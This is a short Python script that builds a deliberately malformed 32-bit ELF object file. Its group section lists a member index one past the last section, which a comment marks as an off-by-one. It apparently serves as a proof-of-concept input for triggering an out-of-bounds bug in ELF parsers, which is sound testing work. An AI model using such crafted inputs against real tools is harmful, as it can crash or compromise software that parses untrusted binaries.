import struct, sys

SHT_NULL=0; SHT_PROGBITS=1; SHT_STRTAB=3; SHT_GROUP=17
SHNUM=4
shentsize=40

ehsize=52
strtab=b"\x00.group\x00"          # offset 52, size 8
group_data=struct.pack("<II",1,SHNUM)  # Member 1=1 (signature), Member 2=g_count -> off-by-one
off_strtab=ehsize
off_group=off_strtab+len(strtab)
off_shdr=off_group+len(group_data)
shoff=off_shdr

ehdr=bytearray(52)
ehdr[0:4]=b"\x7fELF"
ehdr[4]=1      # ELFCLASS32
ehdr[5]=1      # ELFDATA2LSB
ehdr[6]=1      # EV_CURRENT
struct.pack_into("<HHIIIIIHHHHHH",ehdr,16,
    1,          # e_type ET_REL
    3,          # e_machine EM_386
    1,          # e_version
    0,          # e_entry
    0,          # e_phoff
    shoff,      # e_shoff
    0,          # e_flags
    52,         # e_ehsize
    0,0,        # phentsize, phnum
    shentsize,  # e_shentsize
    SHNUM,      # e_shnum
    1)          # e_shstrndx -> strtab

def shdr(name,typ,off,size,link=0,info=0,entsize=0,flags=0,align=0):
    return struct.pack("<IIIIIIIIII",name,typ,flags,0,off,size,link,info,align,entsize)

sh=[shdr(0,SHT_NULL,0,0),
    shdr(0,SHT_STRTAB,off_strtab,len(strtab)),
    shdr(1,SHT_GROUP,off_group,len(group_data),entsize=4),
    shdr(0,SHT_PROGBITS,0,0)]

blob=bytes(ehdr)+strtab+group_data+b"".join(sh)
open(sys.argv[1],"wb").write(blob)
print("wrote",sys.argv[1],len(blob),"bytes; shoff=%d shnum=%d g_count=%d"%(shoff,SHNUM,SHNUM))
